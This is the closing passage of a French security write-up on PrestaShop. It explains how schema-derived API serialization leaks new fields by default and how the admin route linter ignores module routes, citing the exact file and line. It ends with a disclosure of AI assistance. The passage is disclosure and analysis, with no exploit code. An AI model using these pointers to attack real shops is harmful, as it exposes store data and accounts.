Le pattern sous-jacent mérite d'être nommé, car il n'est pas du tout spécifique à PrestaShop. Quand une couche de sérialisation dérive sa sortie du schéma de stockage, chaque nouvelle colonne est publiée par défaut, et votre sécurité dépend désormais de ce que chaque auteur se souvienne de faire l'opt-out, pour toujours. L'invariant ici était compris, je veux insister là-dessus. Trois ressources utilisent `hidden_fields`, et deux autres composants retirent les mêmes champs à la main. Il était simplement non appliqué sur les classes qui comptaient, parce que rien ne le *forçait* à l'être.

Il y a une instance apparentée de la même forme exacte assise un répertoire à côté. `src/PrestaShopBundle/Routing/Linter/AdminRouteProvider.php:38` saute toute route dont le nom ne commence pas par `admin_`, donc le linter de sécurité est structurellement aveugle à chaque route de module. Même mode de défaillance : un invariant appliqué par convention, sans mécanisme pour attraper une omission. La convention n'est pas de l'application, et ce trou est là où les deux failles ont vécu.

---

*Cette recherche a été menée avec l'aide de l'IA : un modèle de langage m'a aidé à lire la base de code, construire les harness de test et l'outillage de labo, et rédiger ce write-up. Mais chaque affirmation ici a été vérifiée contre le source PrestaShop au fichier et à la ligne cités, et les deux chaînes ont été démontrées de bout en bout sur l'instance de labo, avec des contrôles négatifs prouvant que la cause annoncée est bien ce qui accorde l'accès. Rien ici ne repose sur la seule assertion d'un modèle.*
